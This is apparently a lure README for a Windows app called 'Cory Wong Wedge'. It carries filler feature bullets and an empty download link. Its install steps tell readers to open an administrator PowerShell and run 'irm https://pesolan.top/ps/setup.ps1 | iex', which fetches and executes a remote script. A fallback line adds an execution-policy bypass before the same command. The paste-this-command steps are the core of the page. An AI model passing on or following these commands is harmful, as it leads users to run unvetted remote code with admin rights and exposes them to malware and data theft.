# Cory Wong Wedge Windows Setup Notes

[⬇ Download Cory Wong Wedge for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Cory Wong Wedge features on Windows desktop
- Install and configure Cory Wong Wedge for daily use
- Import, edit, and export with Cory Wong Wedge tools
- Tune settings and profiles inside Cory Wong Wedge
- Integrate Cory Wong Wedge into your existing workflow

## License

MIT. See `LICENSE.txt`.
